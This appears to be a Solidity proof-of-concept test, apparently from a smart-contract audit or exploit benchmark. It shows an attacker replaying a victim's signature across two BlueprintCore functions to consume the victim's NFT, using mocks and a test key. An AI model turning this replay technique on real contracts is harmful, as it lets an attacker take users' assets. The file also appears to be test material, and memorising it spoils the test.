// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_558_L10_r1 is ExhibitHarness {
    MockERC721 nft;
    address victim;
    uint256 constant VICTIM_PK = 0xA11CE;
    address attacker = address(0xBEEF);
    string constant PROPOSAL = "proposal";
    string constant SERVER = "https://example.com";

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);

        victim = vm.addr(VICTIM_PK);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(victim, 1);
        nft.mint(victim, 2);

        bytes32 pBefore = keccak256("pBefore");
        bytes32 pAfter = keccak256("pAfter");
        bytes32 pReplay = keccak256("pReplay");

        // Before probe: legitimate createAgentWithNFT with tokenId 1
        vm.prank(victim);
        bool okBefore = _probe(
            "createAgentWithNFT",
            address(blueprint),
            abi.encodeCall(BlueprintCore.createAgentWithNFT, (pBefore, PROPOSAL, address(0), SERVER, 1))
        );
        assertTrue(okBefore, "before probe failed");

        // Victim signs deployment digest intended for createAgentWithTokenWithSig
        bytes memory sig = _sign(pReplay);

        // Attacker replays the same signature into createAgentWithSigWithNFT with tokenId 2
        vm.prank(attacker);
        blueprint.createAgentWithSigWithNFT(pReplay, PROPOSAL, address(0), SERVER, sig, 2);

        // After probe: victim tries to use tokenId 2 legitimately on a fresh project
        vm.prank(victim);
        bool okAfter = _probe(
            "createAgentWithNFT",
            address(blueprint),
            abi.encodeCall(BlueprintCore.createAgentWithNFT, (pAfter, PROPOSAL, address(0), SERVER, 2))
        );
        assertFalse(okAfter, "after probe should revert");
    }

    function _sign(bytes32 projectId) private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, PROPOSAL, SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        return abi.encodePacked(r, s, v);
    }
}
